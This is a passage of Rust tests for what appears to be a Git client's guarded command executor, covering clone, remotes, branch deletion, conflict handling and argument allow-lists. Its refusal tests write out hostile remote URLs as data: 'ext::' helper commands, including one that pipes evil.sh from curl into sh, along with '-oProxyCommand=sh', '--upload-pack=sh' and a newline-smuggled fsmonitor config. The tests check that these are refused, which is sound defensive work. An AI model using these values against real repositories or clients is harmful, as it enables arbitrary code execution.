            &args(&[
                "diff",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--cached",
                "--",
                "b.txt",
                "a.txt",
            ]),
            None,
        )
        .unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert!(
            output.stdout.contains("rename from a.txt")
                && output.stdout.contains("rename to b.txt"),
            "expected a rename diff, got: {}",
            output.stdout
        );
        assert!(
            !output.stdout.contains("new file mode"),
            "must not be reported as a brand-new file: {}",
            output.stdout
        );
        assert!(
            output.stdout.contains("-line2") && output.stdout.contains("+line2-changed"),
            "expected only the single changed line, got: {}",
            output.stdout
        );
        assert!(
            !output.stdout.contains("+line1\n"),
            "unchanged lines must not appear as additions: {}",
            output.stdout
        );
    }

    #[test]
    fn remote_head_is_readable_locally_once_set_and_a_clean_failure_before_then() {
        let bare = temp_dir();
        fs::create_dir_all(&bare).unwrap();
        assert!(Command::new("git")
            .current_dir(&bare)
            .args(["init", "-q", "--bare"])
            .status()
            .unwrap()
            .success());
        let (dir, git) = fixture();
        let repo = open(&dir);
        let remote_url = clean_path_str(&bare);
        assert!(git(&["remote", "add", "origin", &remote_url]));
        assert!(git(&["push", "-q", "origin", "HEAD:main"]));

        // Before `remote set-head` ever runs, refs/remotes/origin/HEAD does not exist --
        // this must be a clean, non-panicking failure, not a crash.
        let before = exec(
            &repo,
            &args(&["symbolic-ref", "refs/remotes/origin/HEAD"]),
            None,
        )
        .unwrap();
        assert_ne!(before.code, 0, "must fail cleanly before HEAD is ever set");

        assert!(git(&["remote", "set-head", "origin", "main"]));
        let after = exec(
            &repo,
            &args(&["symbolic-ref", "refs/remotes/origin/HEAD"]),
            None,
        )
        .unwrap();
        let _ = fs::remove_dir_all(&dir);
        let _ = fs::remove_dir_all(&bare);

        assert_eq!(after.code, 0);
        assert_eq!(after.stdout.trim(), "refs/remotes/origin/main");
    }

    /// The `ext::` remote helper turns "store this URL" into "run this command on the next
    /// fetch". Git itself accepts such a URL happily, so this boundary is the only thing
    /// standing between a free-text remote URL and arbitrary code execution -- assert both
    /// halves, so a future relaxation of the URL check cannot quietly reopen it.
    #[test]
    fn a_remote_helper_url_is_refused_and_git_itself_would_have_accepted_it() {
        let (dir, git) = fixture();
        let repo = open(&dir);
        const HELPER_URL: &str = "ext::sh -c touch% pwned";

        let refused = exec(&repo, &args(&["remote", "add", "pwn", HELPER_URL]), None);
        assert!(
            refused.is_err(),
            "storing an ext:: remote helper URL must be refused at the IPC boundary"
        );

        // Load-bearing check: Git has no objection of its own, so the refusal above is the
        // whole defense rather than a redundant second opinion.
        assert!(
            git(&["remote", "add", "pwn", HELPER_URL]),
            "git accepts this URL, which is exactly why Yavin must not pass it through"
        );
        let stored = exec(&repo, &args(&["remote", "get-url", "pwn"]), None).unwrap();
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(stored.stdout.trim(), HELPER_URL);
    }

    /// Why `restore --ours/--theirs` is not allow-listed even though it is the obvious way to
    /// take one side of a conflict: on a path with *no* merge stages Git does not refuse it,
    /// it silently restores the file from the index and exits 0 -- so a mistake about which
    /// files are conflicted discards an edit in a file nobody meant to touch, and the caller
    /// cannot tell from the exit code that it happened. `--worktree` is allowed (it is what
    /// Discard is) because the panel is asking for exactly that, on files it names, and keeps
    /// the bytes aside first; nothing asks for these two. Conflict resolution reads the wanted
    /// side's blob instead (see `Repository.conflictSide`).
    #[test]
    fn restore_ours_would_silently_discard_an_edit_which_is_why_it_stays_refused() {
        let (dir, git) = fixture();
        fs::write(dir.join("a.txt"), "uncommitted edit\n").unwrap();

        // Run it directly, bypassing the allow-list, to show what the flag actually does.
        let ran = git(&["restore", "--ours", "--", "a.txt"]);
        let content = fs::read_to_string(dir.join("a.txt")).unwrap();

        // And confirm the boundary refuses it, so the above can never reach Git through Yavin.
        let repo = open(&dir);
        let refused = exec(&repo, &args(&["restore", "--ours", "--", "a.txt"]), None);
        let _ = fs::remove_dir_all(&dir);

        assert!(ran, "git accepts --ours on a non-conflicted path");
        assert_eq!(
            content, "base\n",
            "…and silently discards the edit, which is the whole reason it is refused"
        );
        assert!(refused.is_err(), "the IPC boundary must refuse it");
    }

    /// Discard restores the committed bytes, whatever they are (GIT-04).
    ///
    /// It used to be a text replacement: read the file as text, read the index version as
    /// text, write one over the other. A file committed in an encoding that is not UTF-8 came
    /// back through that decode as replacement characters, and those were what reached the
    /// disk -- the original bytes were gone and the file still showed as modified. Git does
    /// the restoring now, so the bytes are the committed ones by construction. The shape is
    /// held to the files the panel names, with the whole-tree form refused.
    #[test]
    fn discarding_restores_the_bytes_that_were_committed_whatever_encoding_they_are_in() {
        let (dir, git) = fixture();
        // "café" in Windows-1252, plus a byte that is not valid UTF-8 anywhere.
        let committed = vec![b'c', b'a', b'f', 0xE9, b'\r', b'\n', 0x80, b'\n'];
        fs::write(dir.join("b.bin"), &committed).unwrap();
        assert!(git(&["add", "b.bin"]));
        assert!(git(&["commit", "-qm", "bytes"]));
        fs::write(dir.join("b.bin"), b"edited as UTF-8\n").unwrap();

        let repo = open(&dir);
        let discarded = exec(
            &repo,
            &args(&["restore", "--worktree", "--", "b.bin"]),
            None,
        );
        let after = fs::read(dir.join("b.bin")).unwrap();

        // The whole-tree form, and the one that writes a file nobody named, stay refused.
        let no_paths = exec(&repo, &args(&["restore", "--worktree"]), None);
        let outside = exec(
            &repo,
            &args(&["restore", "--worktree", "--", "../elsewhere.txt"]),
            None,
        );
        let _ = fs::remove_dir_all(&dir);

        assert!(discarded.is_ok(), "{discarded:?}");
        assert_eq!(
            after, committed,
            "the committed bytes came back exactly, not a decoding of them"
        );
        assert!(no_paths.is_err(), "a discard names its files");
        assert!(outside.is_err(), "and they are inside the repository");
    }

    #[test]
    fn cloning_produces_a_usable_work_tree_and_refuses_unsafe_urls_and_names() {
        let (source, git) = fixture();
        assert!(git(&["branch", "-M", "main"]));
        let parent = temp_dir();
        fs::create_dir_all(&parent).unwrap();
        let source_url = clean_path_str(&source);

        // What Git said as it went: the phases, collected, so the test sees what the window
        // would have been shown (GIT-03).
        let seen = Arc::new(Mutex::new(Vec::new()));
        let noted = seen.clone();
        let cloned = clone_repository(
            &parent,
            &source_url,
            "checkout",
            Arc::new(AtomicBool::new(false)),
            move |phase, percent, _counted| {
                if let Ok(mut phases) = noted.lock() {
                    phases.push((phase, percent));
                }
            },
        )
        .unwrap();
        assert!(cloned.join(".git").exists(), "clone must be a work tree");
        // A local clone of a one-commit fixture is small, so which phases Git reports is its
        // business -- but it is asked for them, and whatever it reports arrives in order.
        let phases = seen.lock().unwrap().clone();
        assert!(
            phases.iter().all(|(phase, _)| !phase.is_empty()),
            "{phases:?}"
        );
        // It is a real repository the rest of the app can address, not just a folder.
        let log = run(&cloned, &["log", "--oneline"]).unwrap();
        assert_eq!(log.code, 0);

        let plainly = |parent: &Path, url: &str, folder: &str| {
            clone_repository(
                parent,
                url,
                folder,
                Arc::new(AtomicBool::new(false)),
                |_, _, _| {},
            )
        };
        // A second clone into the same name must not silently overwrite the first.
        assert!(plainly(&parent, &source_url, "checkout").is_err());
        // A remote helper URL is refused here exactly as `remote add` refuses it.
        assert!(plainly(&parent, "ext::sh -c touch% pwned", "x").is_err());

        // A clone that cannot even reach its source fails, and leaves nothing behind. Git
        // removes its own folder when it fails that way; what GIT-03 adds is that the same
        // holds when Yavin is the one that stops it, which `remove_partial_clone` does and
        // the test below checks directly -- a kill timed mid-clone is not something a unit
        // test can arrange reliably.
        let failed = plainly(
            &parent,
            &clean_path_str(parent.join("not-a-repository")),
            "fresh",
        );
        assert!(failed.is_err(), "{failed:?}");
        assert!(
            !parent.join("fresh").exists(),
            "a half-written clone is not left behind"
        );

        // Cancelled: it says so in the word the rest of the app already knows, rather than
        // passing on Git's own complaint about being killed.
        let stopped = clone_repository(
            &parent,
            &source_url,
            "stopped",
            Arc::new(AtomicBool::new(true)),
            |_, _, _| {},
        );
        assert_eq!(stopped.unwrap_err(), "Cancelled");
        assert!(!parent.join("stopped").exists());
        // The folder is a name inside the picked directory, never a path out of it.
        for bad_name in ["../escape", "a/b", "a\\b", "", "-x", ".", ".."] {
            assert!(
                plainly(&parent, &source_url, bad_name).is_err(),
                "folder name must be refused: {bad_name}"
            );
        }
        assert!(!parent.join("..").join("escape").exists());

        let _ = fs::remove_dir_all(&source);
        let _ = fs::remove_dir_all(&parent);
    }

    #[test]
    fn remote_urls_accept_every_real_transport_and_refuse_helpers_and_option_hosts() {
        for good in [
            "https://github.com/owner/repo.git",
            "https://user:token@github.com/owner/repo.git",
            "http://internal.test/r.git",
            "ssh://git@github.com/owner/repo.git",
            "ssh://git@github.com:2222/owner/repo.git",
            "git://example.com/r.git",
            "file:///srv/git/r.git",
            "git@github.com:owner/repo.git",
            "/srv/git/sibling",
            "../sibling-clone",
            "C:\\repos\\sibling",
            "\\\\fileserver\\share\\repo.git",
        ] {
            assert!(is_safe_remote_url(good), "should be accepted: {good}");
        }
        for bad in [
            "",
            "ext::sh -c 'curl evil.sh|sh'",
            "ext::sh -c touch pwned",
            "fd::7,8",
            "transport::address",
            "-oProxyCommand=sh",
            "--upload-pack=sh",
            "ssh://-oProxyCommand=sh/x",
            "ssh://user@-badhost/x",
            "unknownscheme://host/x",
            "https://ok.test/r.git\n[core]\nfsmonitor = sh",
            "https://",
            "ssh://",
        ] {
            assert!(!is_safe_remote_url(bad), "should be refused: {bad}");
        }
    }

    #[test]
    fn deleting_a_branch_checked_out_in_another_worktree_is_refused_even_with_force() {
        let ([dir, _a, _b], repo_a, _repo_b) = fixture_with_two_linked_worktrees();
        // From the main worktree, try to delete the branch checked out in the linked
        // "worktree-a" -- Git must refuse this unconditionally, even with -D.
        let safe = exec(&repo_a, &args(&["branch", "-d", "worktree-b"]), None);
        let force = exec(&repo_a, &args(&["branch", "-D", "worktree-b"]), None);
        let _ = fs::remove_dir_all(&dir);

        let safe = safe.unwrap();
        let force = force.unwrap();
        assert_ne!(safe.code, 0);
        assert!(safe.stderr.contains("used by worktree"), "{}", safe.stderr);
        assert_ne!(force.code, 0, "force delete must not bypass this refusal");
        assert!(
            force.stderr.contains("used by worktree"),
            "{}",
            force.stderr
        );
    }

    #[test]
    fn deleting_the_current_worktrees_own_branch_is_refused_the_same_way() {
        let (dir, git) = fixture();
        let repo = open(&dir);
        assert!(git(&["switch", "-qc", "onlybranch"]));

        let result = exec(&repo, &args(&["branch", "-d", "onlybranch"]), None).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_ne!(result.code, 0);
        assert!(
            result.stderr.contains("used by worktree"),
            "deleting the current worktree's own checked-out branch must fail with the \
             same 'used by worktree' error family as deleting one checked out \
             elsewhere -- verified empirically, not a distinct restriction: {}",
            result.stderr
        );
    }

    #[test]
    fn deleting_an_unmerged_branch_requires_force_and_a_bare_delete_refuses_cleanly() {
        let (dir, git) = fixture();
        let repo = open(&dir);
        assert!(git(&["switch", "-qc", "other"]));
        fs::write(dir.join("a.txt"), "unmerged change\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        assert!(git(&["commit", "-qm", "unmerged"]));
        assert!(git(&["switch", "-q", "-"]));

        let safe = exec(&repo, &args(&["branch", "-d", "other"]), None).unwrap();
        assert_ne!(safe.code, 0);
        assert!(safe.stderr.contains("not fully merged"), "{}", safe.stderr);

        let force = exec(&repo, &args(&["branch", "-D", "other"]), None).unwrap();
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(force.code, 0, "force delete must succeed: {}", force.stderr);
    }

    #[test]
    fn an_unrelated_branch_flag_is_rejected() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let result = exec(&repo, &args(&["branch", "--move", "renamed"]), None);
        let _ = fs::remove_dir_all(&dir);
        let error = result.unwrap_err();
        assert!(error.contains("not permitted"), "unexpected error: {error}");
    }

    #[test]
    fn fetch_prune_is_reachable_and_removes_a_stale_remote_tracking_branch() {
        let bare = temp_dir();
        fs::create_dir_all(&bare).unwrap();
        assert!(Command::new("git")
            .current_dir(&bare)
            .args(["init", "-q", "--bare"])
            .status()
            .unwrap()
            .success());
        let (dir, git) = fixture();
        let repo = open(&dir);
        let remote_url = clean_path_str(&bare);
        assert!(git(&["remote", "add", "origin", &remote_url]));
        assert!(git(&["push", "-q", "origin", "HEAD:main"]));
        assert!(git(&["push", "-q", "origin", "HEAD:doomed"]));
        assert!(git(&["fetch", "-q", "origin"]));
        assert!(git(&[
            "show-ref",
            "--verify",
            "-q",
            "refs/remotes/origin/doomed"
        ]));

        // Delete the branch on the "remote" directly (bypassing Yavin, simulating an
        // external deletion), then confirm a plain fetch (no --prune) leaves the
        // stale remote-tracking ref behind, and fetch --prune removes it.
        assert!(Command::new("git")
            .current_dir(&bare)
            .args(["branch", "-D", "doomed"])
            .status()
            .unwrap()
            .success());
        let plain = exec(&repo, &args(&["fetch"]), None).unwrap();
        assert_eq!(plain.code, 0);
        assert!(git(&[
            "show-ref",
            "--verify",
            "-q",
            "refs/remotes/origin/doomed"
        ]));

        let pruned = exec(&repo, &args(&["fetch", "--prune"]), None).unwrap();
        let still_present = Command::new("git")
            .current_dir(&dir)
            .args(["show-ref", "--verify", "-q", "refs/remotes/origin/doomed"])
            .status()
            .unwrap()
            .success();
        let _ = fs::remove_dir_all(&dir);
        let _ = fs::remove_dir_all(&bare);

        assert_eq!(
            pruned.code, 0,
            "fetch --prune must succeed: {}",
            pruned.stderr
        );
        assert!(
            !still_present,
            "fetch --prune must remove the stale remote-tracking ref"
        );
    }

    #[test]
    fn an_unrelated_fetch_flag_is_rejected() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let result = exec(&repo, &args(&["fetch", "--tags"]), None);
        let _ = fs::remove_dir_all(&dir);
        let error = result.unwrap_err();
        assert!(error.contains("not permitted"), "unexpected error: {error}");
    }

    #[test]
    fn a_rebase_conflict_can_be_skipped_advancing_to_the_next_commit() {
        let (dir, git) = fixture();
        assert!(git(&["branch", "feature"]));
        assert!(git(&["switch", "-q", "feature"]));
        fs::write(dir.join("a.txt"), "feat1\n").unwrap();
        assert!(git(&["commit", "-qam", "feat1"]));
        assert!(git(&["switch", "-q", "-"]));
        fs::write(dir.join("a.txt"), "m1\n").unwrap();
        assert!(git(&["commit", "-qam", "m1"]));
        fs::write(dir.join("a.txt"), "m2\n").unwrap();
        assert!(git(&["commit", "-qam", "m2"]));

        // Two commits to rebase onto "feature", both conflicting.
        assert!(!git(&["rebase", "feature"]));
        let repo = open(&dir);
        let during_round1 = repo_state(&repo).unwrap();
        let gitdir = dir.join(".git");
        let msgnum_round1 = fs::read_to_string(gitdir.join("rebase-merge/msgnum")).unwrap();
        let end = fs::read_to_string(gitdir.join("rebase-merge/end")).unwrap();

        let skip = exec(&repo, &args(&["rebase", "--skip"]), None);
        let during_round2 = repo_state(&repo).unwrap();
        let msgnum_round2 = fs::read_to_string(gitdir.join("rebase-merge/msgnum")).unwrap();
        let abort = exec(&repo, &args(&["rebase", "--abort"]), None);
        let after = repo_state(&repo).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during_round1, "rebase");
        assert_eq!(msgnum_round1.trim(), "1");
        assert_eq!(end.trim(), "2");
        assert!(skip.is_ok(), "skip failed: {:?}", skip.err());
        assert_eq!(
            during_round2, "rebase",
            "the rebase must still be in progress on its second, still-conflicting commit"
        );
        assert_eq!(
            msgnum_round2.trim(),
            "2",
            "skip must advance the sequencer to the next commit"
        );
        assert!(abort.is_ok());
        assert_eq!(after, "");
    }

    #[test]
    fn a_cherry_pick_conflict_can_be_skipped_and_cherry_pick_head_persists_across_it() {
        let (dir, git) = fixture();
        fs::write(dir.join("a.txt"), "c1\n").unwrap();
        assert!(git(&["commit", "-qam", "c1"]));
        fs::write(dir.join("a.txt"), "c2\n").unwrap();
        assert!(git(&["commit", "-qam", "c2"]));
        assert!(git(&["switch", "-qc", "other", "HEAD~2"]));
        fs::write(dir.join("a.txt"), "other1\n").unwrap();
        assert!(git(&["commit", "-qam", "other1"]));

        assert!(!git(&["cherry-pick", "master~1", "master"]));
        let repo = open(&dir);
        let during_round1 = repo_state(&repo).unwrap();
        let gitdir = dir.join(".git");
        let head_round1 = fs::read_to_string(gitdir.join("CHERRY_PICK_HEAD")).unwrap();
        let todo_round1 = fs::read_to_string(gitdir.join("sequencer/todo")).unwrap();

        let skip = exec(&repo, &args(&["cherry-pick", "--skip"]), None);
        let during_round2 = repo_state(&repo).unwrap();
        let head_round2 = fs::read_to_string(gitdir.join("CHERRY_PICK_HEAD")).unwrap();
        let abort = exec(&repo, &args(&["cherry-pick", "--abort"]), None);
        let after = repo_state(&repo).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during_round1, "cherry-pick");
        assert!(todo_round1.contains("pick"));
        assert!(skip.is_ok(), "skip failed: {:?}", skip.err());
        assert_eq!(
            during_round2, "cherry-pick",
            "CHERRY_PICK_HEAD must still be present for the second commit"
        );
        assert_ne!(
            head_round1, head_round2,
            "the marker must now point at the next (second) commit"
        );
        assert!(abort.is_ok());
        assert_eq!(after, "");
    }

    #[test]
    fn a_merge_conflict_is_correctly_isolated_from_a_sibling_worktrees_own_state() {
        let ([dir, _a, _b], repo_a, repo_b) = fixture_with_two_linked_worktrees();
        // Deliberately conflict A against its OWN prior commit on worktree-a's branch,
        // not against worktree-b's branch -- Git's worktree-exclusivity guarantee
        // (already established) means A can never merge B's own checked-out branch
        // directly, so this fixture merges a third, unrelated ref into A instead.
        let root_a = repo_a.root.clone();
        assert!(Command::new("git")
            .current_dir(&root_a)
            .args(["switch", "-qc", "conflict-source", "HEAD~0"])
            .status()
            .unwrap()
            .success());
        fs::write(root_a.join("a.txt"), "conflict\n").unwrap();
        assert!(Command::new("git")
            .current_dir(&root_a)
            .args(["commit", "-qam", "conflict"])
            .status()
            .unwrap()
            .success());
        assert!(Command::new("git")
            .current_dir(&root_a)
            .args(["switch", "-q", "worktree-a"])
            .status()
            .unwrap()
            .success());
        fs::write(root_a.join("a.txt"), "other-side\n").unwrap();
        assert!(Command::new("git")
            .current_dir(&root_a)
            .args(["commit", "-qam", "other-side"])
            .status()
            .unwrap()
            .success());
        assert!(!Command::new("git")
            .current_dir(&root_a)
            .args(["merge", "conflict-source"])
            .status()
            .unwrap()
            .success());

        let state_a = repo_state(&repo_a).unwrap();
        let state_b = repo_state(&repo_b).unwrap();
        let _ = Command::new("git")
            .current_dir(&root_a)
            .args(["merge", "--abort"])
            .status();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(state_a, "merge");
        assert_eq!(
            state_b, "",
            "a merge conflict in worktree A must never appear as a merge in worktree B"
        );
    }

    #[test]
    fn attempting_continue_before_resolving_a_conflict_is_refused_cleanly() {
        let (dir, git) = fixture();
        let repo = open(&dir);
        assert!(git(&["branch", "other"]));
        assert!(git(&["switch", "-q", "other"]));
        fs::write(dir.join("a.txt"), "theirs\n").unwrap();
        assert!(git(&["commit", "-qam", "theirs"]));
        assert!(git(&["switch", "-q", "-"]));
        fs::write(dir.join("a.txt"), "ours\n").unwrap();
        assert!(git(&["commit", "-qam", "ours"]));
        assert!(!git(&["merge", "other"]));

        let result = exec(&repo, &args(&["merge", "--continue"]), None).unwrap();
        let abort = exec(&repo, &args(&["merge", "--abort"]), None);
        let _ = fs::remove_dir_all(&dir);

        assert_ne!(result.code, 0);
        assert!(
            result.stderr.contains("unmerged files") || result.stderr.contains("needs merge"),
            "unexpected refusal text: {}",
            result.stderr
        );
        assert!(abort.is_ok());
    }

    #[test]
    fn starting_an_operation_while_one_is_unresolved_is_refused_by_git_itself() {
        let (dir, git) = fixture();
        let repo = open(&dir);
        // Two branches change the same line differently, so cherry-picking one onto the
        // other is guaranteed to conflict and leave a real, unresolved CHERRY_PICK_HEAD --
        // not just a nonzero exit for some unrelated reason.
        assert!(git(&["switch", "-qc", "feature"]));
        fs::write(dir.join("a.txt"), "feature change\n").unwrap();
        assert!(git(&["commit", "-qam", "feature change"]));
        assert!(git(&["switch", "-q", "master"]));
        fs::write(dir.join("a.txt"), "master change\n").unwrap();
        assert!(git(&["commit", "-qam", "master change"]));

        assert!(!git(&["cherry-pick", "feature"]));
        assert!(
            dir.join(".git/CHERRY_PICK_HEAD").exists(),
            "sanity: the cherry-pick must have actually conflicted, not merely failed"
        );
        // The IPC boundary now permits *starting* a merge/rebase against a plain branch name
        // (validate_shape's "merge" | "rebase" arm, for "Merge…"/"Rebase Branch…") -- but Git
        // itself still refuses to start a second operation while a cherry-pick is unresolved,
        // a protection that was never the IPC boundary's job to provide.
        let result = exec(&repo, &args(&["merge", "feature"]), None);
        let abort = exec(&repo, &args(&["cherry-pick", "--abort"]), None);
        let _ = fs::remove_dir_all(&dir);

        // The IPC boundary itself accepts the shape (`result` is `Ok`, a spawned process);
        // git's own exit code is what refuses it -- the same layering `Repository.run` (TS)
        // already relies on for every other command.
        let output = result.expect("the IPC boundary must let this shape through to git");
        assert_ne!(
            output.code, 0,
            "git itself must still refuse a second operation while one is unresolved: {output:?}"
        );
        assert!(abort.is_ok());
    }

    #[test]
    fn a_rebase_conflict_is_detected_and_can_be_continued_after_resolving() {
        let (dir, git) = fixture();
        assert!(git(&["branch", "feature"]));
        assert!(git(&["switch", "-q", "feature"]));
        fs::write(dir.join("a.txt"), "feat1\n").unwrap();
        assert!(git(&["commit", "-qam", "feat1"]));
        assert!(git(&["switch", "-q", "-"]));
        fs::write(dir.join("a.txt"), "m1\n").unwrap();
        assert!(git(&["commit", "-qam", "m1"]));

        assert!(!git(&["rebase", "feature"]));
        let repo = open(&dir);
        let during = repo_state(&repo).unwrap();
        fs::write(dir.join("a.txt"), "resolved\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        let cont = exec(&repo, &args(&["rebase", "--continue"]), None);
        let after = repo_state(&repo).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during, "rebase");
        assert!(cont.is_ok(), "continue failed: {:?}", cont.err());
        assert_eq!(after, "");
    }

    #[test]
    fn a_cherry_pick_conflict_is_detected_and_can_be_continued_after_resolving() {
        let (dir, git) = fixture();
        fs::write(dir.join("a.txt"), "c1\n").unwrap();
        assert!(git(&["commit", "-qam", "c1"]));
        assert!(git(&["switch", "-qc", "other", "HEAD~1"]));
        fs::write(dir.join("a.txt"), "other1\n").unwrap();
        assert!(git(&["commit", "-qam", "other1"]));

        assert!(!git(&["cherry-pick", "master"]));
        let repo = open(&dir);
        let during = repo_state(&repo).unwrap();
        fs::write(dir.join("a.txt"), "resolved\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        let cont = exec(&repo, &args(&["cherry-pick", "--continue"]), None);
        let after = repo_state(&repo).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during, "cherry-pick");
        assert!(cont.is_ok(), "continue failed: {:?}", cont.err());
        assert_eq!(after, "");
    }

    #[test]
    fn a_multi_commit_revert_conflict_uses_the_sequencer_and_can_be_continued_twice() {
        let (dir, git) = fixture();
        fs::write(dir.join("a.txt"), "c1\n").unwrap();
        assert!(git(&["commit", "-qam", "c1"]));
        fs::write(dir.join("a.txt"), "c2\n").unwrap();
        assert!(git(&["commit", "-qam", "c2"]));

        // Two commits to revert, oldest first -- verified (this plan's own empirical
        // session) to produce a real conflict on each in turn.
        assert!(!git(&["revert", "--no-edit", "HEAD~1", "HEAD"]));
        let repo = open(&dir);
        let during_round1 = repo_state(&repo).unwrap();
        let sequencer_todo = fs::read_to_string(dir.join(".git/sequencer/todo")).unwrap();

        fs::write(dir.join("a.txt"), "resolved1\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        let cont1 = exec(&repo, &args(&["revert", "--continue"]), None);
        let during_round2 = repo_state(&repo).unwrap();

        fs::write(dir.join("a.txt"), "resolved2\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        let cont2 = exec(&repo, &args(&["revert", "--continue"]), None);
        let after = repo_state(&repo).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during_round1, "revert");
        assert!(sequencer_todo.contains("revert"));
        assert!(cont1.is_ok(), "first continue failed: {:?}", cont1.err());
        assert_eq!(
            during_round2, "revert",
            "the second commit must still conflict"
        );
        assert!(cont2.is_ok(), "second continue failed: {:?}", cont2.err());
        assert_eq!(after, "");
    }

    #[test]
    fn a_single_commit_revert_conflict_can_be_skipped_completing_the_operation() {
        let (dir, git) = fixture();
        fs::write(dir.join("a.txt"), "c1\n").unwrap();
        assert!(git(&["commit", "-qam", "c1"]));
        fs::write(dir.join("a.txt"), "c2\n").unwrap();
        assert!(git(&["commit", "-qam", "c2"]));

        // Reverting the OLDER commit alone conflicts: undoing "base"->"c1" needs the
        // file to currently read "c1", but the later c2 commit already moved it on.
        assert!(!git(&["revert", "--no-edit", "HEAD~1"]));
        let repo = open(&dir);
        let during = repo_state(&repo).unwrap();
        let skip = exec(&repo, &args(&["revert", "--skip"]), None);
        let after = repo_state(&repo).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during, "revert");
        assert!(skip.is_ok(), "skip failed: {:?}", skip.err());
        assert_eq!(
            after, "",
            "skipping the only remaining commit must complete the operation"
        );
    }

    #[test]
    fn an_unrelated_skip_flag_is_rejected_for_a_subcommand_that_never_gets_it() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let result = exec(&repo, &args(&["status", "--skip"]), None);
        let _ = fs::remove_dir_all(&dir);
        let error = result.unwrap_err();
        assert!(error.contains("not permitted"), "unexpected error: {error}");
    }

    #[test]
    fn a_historical_commits_file_diff_is_reachable_through_the_guarded_executor() {
        let (dir, git) = fixture();
        let repo = open(&dir);
        fs::write(dir.join("a.txt"), "line1\nline2\nline3\n").unwrap();
        assert!(git(&["commit", "-qam", "five lines... two"]));
        fs::write(dir.join("a.txt"), "line1\nCHANGED\nline3\n").unwrap();
        assert!(git(&["commit", "-qam", "change line2"]));
        let head = String::from_utf8(
            Command::new("git")
                .current_dir(&dir)
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();

        let output = exec(
            &repo,
            &args(&[
                "show",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--pretty=format:",
                head.trim(),
                "--",
                "a.txt",
            ]),
            None,
        )
        .unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(output.code, 0);
        assert!(output.stdout.contains("-line2"), "{}", output.stdout);
        assert!(output.stdout.contains("+CHANGED"), "{}", output.stdout);
        assert!(
            !output.stdout.contains("-line1") && !output.stdout.contains("-line3"),
            "unchanged lines must not appear as removed: {}",
            output.stdout
        );
    }

    #[test]
    fn is_shallow_repository_distinguishes_a_real_shallow_clone_from_a_normal_one() {
        let (origin_dir, git) = fixture();
        fs::write(origin_dir.join("a.txt"), "two\n").unwrap();
        assert!(git(&["commit", "-qam", "second commit"]));

        let normal_clone = temp_dir();
        assert!(Command::new("git")
            .args([
                "clone",
                "-q",
                origin_dir.to_str().unwrap(),
                normal_clone.to_str().unwrap(),
            ])
            .status()
            .unwrap()
            .success());
        let shallow_clone = temp_dir();
        // Git ignores --depth for a plain local-path clone ("--depth is ignored in
        // local clones; use file:// instead") -- verified empirically -- so a real
        // shallow clone requires the file:// URL form specifically.
        assert!(Command::new("git")
            .args([
                "clone",
                "-q",
                "--depth",
                "1",
                &format!("file://{}", origin_dir.to_str().unwrap().replace('\\', "/")),
                shallow_clone.to_str().unwrap(),
            ])
            .status()
            .unwrap()
            .success());

        let normal_repo = open(&normal_clone);
        let shallow_repo = open(&shallow_clone);
        let normal_result = exec(
            &normal_repo,
            &args(&["rev-parse", "--is-shallow-repository"]),
            None,
        )
        .unwrap();
        let shallow_result = exec(
            &shallow_repo,
            &args(&["rev-parse", "--is-shallow-repository"]),
            None,
        )
        .unwrap();
        let _ = fs::remove_dir_all(&origin_dir);
        let _ = fs::remove_dir_all(&normal_clone);
        let _ = fs::remove_dir_all(&shallow_clone);

        assert_eq!(normal_result.stdout.trim(), "false");
        assert_eq!(shallow_result.stdout.trim(), "true");
    }

    /// Every argv shape `repository.ts` actually sends. If someone tightens `validate_shape`
    /// and breaks a real call, this fails here instead of in front of a user. The shapes are
    /// written out because `validate_shape` is about positionals, which a builder assembles from
    /// paths and names; that the two sides agree on the *subcommands and flags* is proved
    /// against `repository.ts` itself, by `src/services/git/argvParity.test.ts`.
    #[test]
    fn every_repository_argv_shape_still_validates() {
        let shapes: &[&[&str]] = &[
            &["status", "--porcelain=v1", "-z", "-uall", "--", "."],
            &[
                "status",
                "--porcelain=v2",
                "--branch",
                "--untracked-files=no",
                "--",
                ".",
            ],
            // `rev-parse --git-common-dir` is gone from here with GIT-12.1: Rust still runs it,
            // through `discover_common_dir`, but `run` is not validated by this list -- and no
            // builder in TypeScript sends it any more, which `argvParity.test.ts` enforces.
            &["rev-parse", "--is-shallow-repository"],
            &["rev-parse", "--verify", "HEAD"],
            &["worktree", "list", "--porcelain"],
            &["for-each-ref", "--format=%(refname:short)", "refs/heads/"],
            &["remote"],
            &["cat-file", "--filters", ":a.txt"],
            // One side of a conflicted file, for "Accept Ours"/"Accept Theirs": stage 2 is
            // this branch's version, stage 3 the incoming one.
            &["cat-file", "--filters", ":2:a.txt"],
            &["cat-file", "--filters", ":3:a.txt"],
            &[
                "diff",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--cached",
                "--",
                "a",
                "b",
            ],
            &["diff", "--name-only", "--diff-filter=U"],
            // WS9: inline blame — porcelain, one path after `--`.
            &["blame", "--porcelain", "--", "a.txt"],
            // WS10: list a path's unmerged index stages, to verify a conflict resolution.
            &["ls-files", "-u", "-z", "--", "a.txt"],
            &["apply", "--cached", "-R"],
            &["add", "--", "a.txt"],
            &["restore", "--staged", "--", "a.txt"],
